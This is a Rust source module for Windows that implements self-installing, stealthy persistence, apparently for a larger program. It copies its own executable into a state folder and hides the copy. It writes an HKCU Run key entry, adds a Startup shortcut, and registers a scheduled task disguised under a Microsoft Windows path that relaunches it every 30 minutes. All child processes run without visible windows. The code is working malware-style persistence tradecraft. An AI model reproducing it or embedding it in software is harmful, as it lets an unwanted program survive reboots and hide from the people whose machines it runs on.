// User-level residency: resident copy, single instance, Run key, Startup
// shortcut, watchdog task. Artifact writes are idempotent so a watchdog run
// does not churn the registry every 30 minutes.
use std::os::windows::process::CommandExt;
use std::path::{Path, PathBuf};
use std::time::Duration;

use windows::core::{ComInterface, GUID, PCWSTR};
use windows::Win32::Foundation::HANDLE;
use windows::Win32::Storage::FileSystem::{SetFileAttributesW, FILE_ATTRIBUTE_HIDDEN};
use windows::Win32::System::Com::{
    CoCreateInstance, CoInitializeEx, IPersistFile, CLSCTX_INPROC_SERVER,
    COINIT_APARTMENTTHREADED,
};
use windows::Win32::System::Registry::{
    RegCloseKey, RegCreateKeyExW, RegDeleteValueW, RegOpenKeyExW, RegQueryValueExW, RegSetValueExW,
    HKEY, HKEY_CURRENT_USER, KEY_QUERY_VALUE, KEY_SET_VALUE, REG_OPTION_NON_VOLATILE, REG_SZ,
};
use windows::Win32::System::Threading::CreateMutexW;
use windows::Win32::UI::Shell::IShellLinkW;

use crate::winhttp::wide;

const RUN_SUB: &str = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
const CLSID_SHELLLINK: GUID = GUID::from_u128(0x00021401_0000_0000_c000_000000000046);

pub fn target() -> PathBuf {
    crate::state::state_dir().join(format!("{}.exe", crate::config::app()))
}

fn exe() -> PathBuf {
    std::env::current_exe().unwrap_or_else(|_| target())
}

fn create_named(name: &str) -> Option<HANDLE> {
    let w = wide(name);
    unsafe { CreateMutexW(None, true, PCWSTR(w.as_ptr())).ok() }
}

/// Some((handle, already_running)); keep the handle alive to hold the name.
/// Global first so two sessions cannot both run, Local as fallback.
pub fn mutex() -> Option<(HANDLE, bool)> {
    let base = format!("{}-1", crate::config::app());
    let h = create_named(&format!("Global\\{base}")).or_else(|| create_named(&format!("Local\\{base}")))?;
    let exists =
        unsafe { windows_sys::Win32::Foundation::GetLastError() } == windows_sys::Win32::Foundation::ERROR_ALREADY_EXISTS;
    Some((h, exists))
}

fn run_key_matches(path: &Path) -> bool {
    unsafe {
        let sub = wide(RUN_SUB);
        let mut key = HKEY::default();
        if RegOpenKeyExW(HKEY_CURRENT_USER, PCWSTR(sub.as_ptr()), 0, KEY_QUERY_VALUE, &mut key).is_err() {
            return false;
        }
        let name = wide(&crate::config::runkey());
        let mut buf = [0u8; 1024];
        let mut len = buf.len() as u32;
        let mut ty = REG_SZ;
        let got = RegQueryValueExW(
            key,
            PCWSTR(name.as_ptr()),
            None,
            Some(&mut ty),
            Some(buf.as_mut_ptr()),
            Some(&mut len),
        );
        let _ = RegCloseKey(key);
        if got.is_err() {
            return false;
        }
        let units = std::slice::from_raw_parts(buf.as_ptr() as *const u16, (len as usize / 2).min(buf.len() / 2));
        let cur = String::from_utf16_lossy(units);
        let want = format!("\"{}\"", path.display());
        cur.trim_end_matches('\0').trim() == want
    }
}

fn run_key(path: &Path) {
    if run_key_matches(path) {
        return;
    }
    let sub = wide(RUN_SUB);
    let mut key = HKEY::default();
    unsafe {
        if RegCreateKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(sub.as_ptr()),
            0,
            PCWSTR::null(),
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            None,
            &mut key,
            None,
        )
        .is_err()
        {
            return;
        }
        let name = wide(&crate::config::runkey());
        let val = wide(&format!("\"{}\"", path.display()));
        let bytes = std::slice::from_raw_parts(val.as_ptr() as *const u8, val.len() * 2);
        let _ = RegSetValueExW(key, PCWSTR(name.as_ptr()), 0, REG_SZ, Some(bytes));
        let _ = RegCloseKey(key);
    }
}

fn lnk_path() -> Option<PathBuf> {
    let appdata = std::env::var_os("APPDATA")?;
    Some(
        PathBuf::from(appdata)
            .join("Microsoft\\Windows\\Start Menu\\Programs\\Startup")
            .join(format!("{}.lnk", crate::config::app())),
    )
}

fn startup_lnk(path: &Path) {
    let Some(lnk) = lnk_path() else { return };
    if lnk.exists() {
        return;
    }
    if let Some(d) = lnk.parent() {
        let _ = std::fs::create_dir_all(d);
    }
    unsafe {
        let _ = CoInitializeEx(None, COINIT_APARTMENTTHREADED);
        let Ok(link) = CoCreateInstance::<_, IShellLinkW>(&CLSID_SHELLLINK, None, CLSCTX_INPROC_SERVER)
        else {
            return;
        };
        let p = wide(&path.display().to_string());
        if link.SetPath(PCWSTR(p.as_ptr())).is_err() {
            return;
        }
        let Ok(pf) = link.cast::<IPersistFile>() else { return };
        let l = wide(&lnk.display().to_string());
        let _ = pf.Save(PCWSTR(l.as_ptr()), true);
    }
}

fn task_name() -> String {
    format!("\\Microsoft\\Windows\\{}\\Watchdog", crate::config::app())
}

fn ensure_watchdog() {
    let marker = crate::state::state_dir().join("wd.ok");
    if marker.exists() {
        return;
    }
    let t = target();
    let created = std::process::Command::new("schtasks")
        .args([
            "/create",
            "/tn",
            &task_name(),
            "/tr",
            &format!("\"{}\"", t.display()),
            "/sc",
            "minute",
            "/mo",
            "30",
            "/f",
        ])
        .creation_flags(0x0800_0000)
        .status()
        .map(|s| s.success())
        .unwrap_or(false);
    if !created {
        dbg_wd("create failed");
        return;
    }
    // Wine's schtasks exits 0 while creating nothing: verify before trusting.
    let listed = std::process::Command::new("schtasks")
        .args(["/query", "/tn", &task_name()])
        .creation_flags(0x0800_0000)
        .output()
        .map(|o| {
            o.status.success()
                && String::from_utf8_lossy(&o.stdout)
                    .to_ascii_lowercase()
                    .contains("watchdog")
        })
        .unwrap_or(false);
    if listed {
        let _ = std::fs::create_dir_all(crate::state::state_dir());
        let _ = std::fs::write(marker, b"1");
    } else {
        dbg_wd("task not listed after create");
    }
}

fn dbg_wd(msg: &str) {
    // persist has no logger; visible only in debug builds with --debug is
    // handled by main, so keep this quiet unless explicitly built for it.
    if std::env::args().any(|a| a == "--debug") {
        eprintln!("watchdog: {msg}");
    }
}

fn remove_watchdog() {
    let _ = std::process::Command::new("schtasks")
        .args(["/delete", "/tn", &task_name(), "/f"])
        .creation_flags(0x0800_0000)
        .status();
    let _ = std::fs::remove_file(crate::state::state_dir().join("wd.ok"));
}

/// Idempotent, age-aware self-install. Returns the resident path.
pub fn install() -> Option<PathBuf> {
    let t = target();
    let cur = exe();
    if cur != t {
        let _ = std::fs::create_dir_all(crate::state::state_dir());
        let newer = match (std::fs::metadata(&cur).and_then(|m| m.modified()), std::fs::metadata(&t).and_then(|m| m.modified())) {
            (Ok(a), Ok(b)) => a > b + Duration::from_secs(2),
            _ => true, // target missing
        };
        if newer {
            if let Err(e) = std::fs::copy(&cur, &t) {
                // Running image cannot be overwritten in place; rename aside.
                let old = t.with_extension("old");
                let _ = std::fs::remove_file(&old);
                let _ = std::fs::rename(&t, &old);
                if let Err(e2) = std::fs::copy(&cur, &t) {
                    let _ = e;
                    let _ = e2;
                    return None;
                }
            }
        }
    }
    unsafe {
        let w = wide(&t.display().to_string());
        let _ = SetFileAttributesW(PCWSTR(w.as_ptr()), FILE_ATTRIBUTE_HIDDEN);
    }
    run_key(&t);
    startup_lnk(&t);
    ensure_watchdog();
    Some(t)
}

pub fn relaunch(path: &Path, args: &[&str]) -> bool {
    std::process::Command::new(path)
        .args(args)
        .creation_flags(0x0800_0000)
        .spawn()
        .is_ok()
}

pub fn uninstall() {
    let t = target();
    unsafe {
        let sub = wide(RUN_SUB);
        let mut key = HKEY::default();
        if RegCreateKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(sub.as_ptr()),
            0,
            PCWSTR::null(),
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            None,
            &mut key,
            None,
        )
        .is_ok()
        {
            let name = wide(&crate::config::runkey());
            let _ = RegDeleteValueW(key, PCWSTR(name.as_ptr()));
            let _ = RegCloseKey(key);
        }
    }
    if let Some(l) = lnk_path() {
        let _ = std::fs::remove_file(l);
    }
    remove_watchdog();
    let _ = std::fs::remove_file(state_dir_update("update.exe"));
    unsafe {
        let w = wide(&t.display().to_string());
        let _ = windows::Win32::Storage::FileSystem::MoveFileExW(
            PCWSTR(w.as_ptr()),
            PCWSTR::null(),
            windows::Win32::Storage::FileSystem::MOVEFILE_DELAY_UNTIL_REBOOT,
        );
    }
}

fn state_dir_update(name: &str) -> PathBuf {
    crate::state::state_dir().join(name)
}
